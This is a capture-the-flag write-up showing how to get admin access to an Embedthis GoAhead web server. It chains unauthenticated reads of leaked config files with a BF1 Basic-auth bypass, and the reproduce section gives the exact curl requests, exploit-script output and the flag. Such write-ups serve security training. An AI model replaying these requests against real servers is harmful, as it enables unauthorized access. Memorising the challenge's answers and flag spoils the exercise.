# VULN#005 — Acme Gateway (GoAhead)

## Category
Web / embedded server exploitation (Battle of Ameria — VULN#005, 30 pts)

## Summary
The target `169.58.126.107:7020` is an nginx front for an **Embedthis GoAhead**
embedded web server built from the supplied `goahead-src.tar.gz`. The archive's
`package.json` says `6.1.1`, but the tree is actually the **pre-6.1.1
security-fix revision** — `src/auth.c` still contains the verified-broken BF1
path (diffing against upstream tag `v6.1.1` confirms the fix is absent).

Two bugs in that revision chain to full admin access:

1. **Config files inside the document root are served** (fixed later by
   `websCheckConfigFiles()`, regression test `config-file-in-documents.tst.ts`).
   The app keeps its auth/route files under `/config/`, so
   `GET /config/auth.txt` and `GET /config/route.txt` return them unauthenticated:

   ```
   route uri=/admin/ auth=basic abilities=manage
   route uri=/
   ---
   user name=svc-acme-prov password=BF1:00128:ILrUswPoHBSweW5R:UW5fySh5ZQ0pUvlwOFBbbz43UElaQeyw roles=administrator
   ```

2. **BF1 Basic-auth bypass** (GOAHEAD-SA-2026-0001, Critical — fixed upstream in
   v6.1.1). For a `BF1:` stored hash the code computes
   `success = websCheckPassword(...)`, then overwrites `wp->password` with the
   stored hash and branchlessly does `pmatch(wp->password, wp->user->password)` —
   comparing the hash with itself. Any password authenticates the user.

With `svc-acme-prov:<anything>` the admin console is reachable, and
`/admin/device-config.json` exposes the device recovery token (the flag).

## Steps
1. **Fingerprint** — `/` and error pages are GoAhead's (nginx only proxies;
   `Server: nginx`, GoAhead error bodies); the directory redirect leaks the
   backend `http://192.168.0.3:8080/`.
2. **Diff the source against the real release** — `src/auth.c` differs from
   upstream `v6.1.1`: no early BF1 return, no session rotation, no PAM account
   checks. The tree is a pre-release revision with the 2026 advisories open.
3. **Find the leaked config** — directory content discovery hits `/config/`
   (302 → `/config/index.html`). Then:
   ```
   GET /config/auth.txt   -> 200 (username + BF1 hash)
   GET /config/route.txt  -> 200 (admin route requires basic/manage)
   ```
4. **Exploit the BF1 bypass** — the admin route uses Basic auth; the leaked
   user is BF1-hashed, so any password is accepted:
   ```
   GET /admin/                    -u svc-acme-prov:anything  -> 302 + session
   GET /admin/index.html          -u svc-acme-prov:anything  -> 200
   GET /admin/device-config.json  -u svc-acme-prov:anything  -> 200
   ```
5. The backup JSON returns the flag.

## Reproduce
```bash
cd BattleofAmeria/Vuln
python3 exploit.py            # defaults to 169.58.126.107:7020
```
Output:
```
[*] leaked /config/auth.txt
    user   = svc-acme-prov
    hash   = BF1:00128:ILrUswPoHBSweW5R:UW5fySh5ZQ0pUvlwOFBbbz43UElaQeyw
    roles  = administrator
[*] BF1 bypass: authenticated to /admin/ with an arbitrary password
...
[+] FLAG: CTF{e0dd76943e73bfa5e49e2496bd55e536}
```

Manual equivalent:
```bash
curl -s http://169.58.126.107:7020/config/auth.txt
curl -s -u svc-acme-prov:x http://169.58.126.107:7020/admin/device-config.json
```

## Flag
`CTF{e0dd76943e73bfa5e49e2496bd55e536}`
